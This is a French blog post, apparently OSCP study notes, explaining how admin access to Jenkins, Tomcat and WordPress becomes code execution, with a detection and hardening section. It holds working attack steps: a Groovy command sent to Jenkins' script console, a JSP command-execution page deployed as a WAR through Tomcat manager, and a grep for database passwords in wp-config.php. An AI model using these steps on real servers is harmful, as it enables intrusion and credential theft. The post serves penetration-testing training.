---
lang: fr
title: "Jenkins, Tomcat, WordPress : quand l'administration exécute du code"
permalink: /posts/admin-panels-that-run-code/
date: 2026-12-27 13:40:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, jenkins, tomcat, wordpress]
description: "Sur ces applications, un accès administrateur vaut déjà exécution de code. Comment entrer, quoi utiliser, quoi nettoyer."
---

## Quand l'utiliser

Quand un scan montre l'une de ces trois applications. Elles ont un point commun : exécuter du code est une **fonction normale** pour l'administrateur. La vraie question est donc de savoir comment le devenir.

## Commandes rapides

Identifiez l'application et sa version :

```bash
curl -sI http://10.10.10.10:8080/login | grep -i x-jenkins
curl -s http://10.10.10.10:8080/does-not-exist | grep -io 'apache tomcat/[0-9.]*'
wpscan --url http://10.10.10.10/ --enumerate vp,vt,u
```

## Comment ça marche

| | Où | Entrer | Exécuter du code |
|---|---|---|---|
| Jenkins | 8080 | console de script ouverte, mot de passe réutilisé | console de script, tâche de build |
| Tomcat | 8080 | `/manager`, mot de passe par défaut, `tomcat-users.xml` | déploiement d'un WAR |
| WordPress | 80, 443 | plugin vulnérable, mot de passe réutilisé | éditeur de plugins ou de thèmes |

### Jenkins

La console de script (`/script`) exécute du Groovy avec les droits du service :

```groovy
println "id".execute().text
```

En ligne de commande, avec un jeton d'API :

```bash
curl -s -u 'admin:<API_TOKEN>' --data-urlencode 'script=println "id".execute().text' \
  http://10.10.10.10:8080/scriptText
```

Regardez aussi l'historique des builds et les réglages des tâches : des mots de passe y traînent souvent. Les secrets stockés par Jenkins peuvent être déchiffrés par le serveur lui-même, donc par quiconque a la console. C'est souvent ce qui mène au reste du réseau.

### Tomcat

Le rôle `manager-gui` donne la page web, `manager-script` l'interface texte ci-dessous. Un compte peut n'avoir que l'un des deux. Une page minimale, `check.jsp` :

```jsp
<%= new java.util.Scanner(Runtime.getRuntime().exec("id").getInputStream()).useDelimiter("\\A").next() %>
```

Empaquetez, déployez, appelez, puis retirez :

```bash
mkdir app && cp check.jsp app/ && (cd app && jar -cf ../check.war *)
curl -u 'deployer:password' -T check.war 'http://10.10.10.10:8080/manager/text/deploy?path=/check'
curl http://10.10.10.10:8080/check/check.jsp
curl -u 'deployer:password' 'http://10.10.10.10:8080/manager/text/undeploy?path=/check'
```

Par défaut, `/manager` ne répond qu'en local sur les versions récentes. Une erreur 403 sans demande de mot de passe veut dire cela, et non un mauvais mot de passe.

### WordPress

Le cœur est rarement le problème : regardez les plugins. `wpscan` a besoin d'une clé d'API gratuite pour afficher les vulnérabilités connues. En administrateur, un plugin peut contenir du code PHP, sauf si `DISALLOW_FILE_MODS` est défini.

Après avoir obtenu un shell, le fichier de configuration donne le mot de passe de la base :

```bash
grep -E "DB_(NAME|USER|PASSWORD|HOST)" /var/www/html/wp-config.php
```

## Erreurs fréquentes

- **Commencer par une attaque au dictionnaire.** Essayez les mots de passe par défaut et ceux déjà trouvés, puis cherchez le fichier de configuration.
- **Modifier le thème actif.** Une erreur de syntaxe et le site tombe. Utilisez un thème inactif, ou un plugin à part.
- **Oublier l'utilisateur.** Ces services tournent rarement en root. C'est un premier accès, pas la fin.
- **Laisser le WAR, le plugin ou la tâche en place.** N'importe qui pourrait s'en servir.

## Détection et atténuation

- Ne jamais exposer ces interfaces sur internet, et les restreindre par le réseau et plusieurs facteurs d'authentification.
- Jenkins : aucun droit aux anonymes, des builds sur des agents séparés, des secrets limités aux tâches qui en ont besoin.
- Tomcat : retirer `/manager` s'il ne sert pas, sinon un compte nominatif avec un seul rôle.
- WordPress : mettre à jour les plugins, supprimer les inutiles, définir `DISALLOW_FILE_MODS`.
- Alerter sur l'accès à `/script`, les déploiements de WAR, les nouveaux fichiers PHP, et un shell lancé par Java ou PHP.

## Références

- [Jenkins : console de script](https://www.jenkins.io/doc/book/managing/script-console/)
- [Tomcat : manager](https://tomcat.apache.org/tomcat-10.1-doc/manager-howto.html)
- [WordPress : durcissement](https://developer.wordpress.org/advanced-administration/security/hardening/)
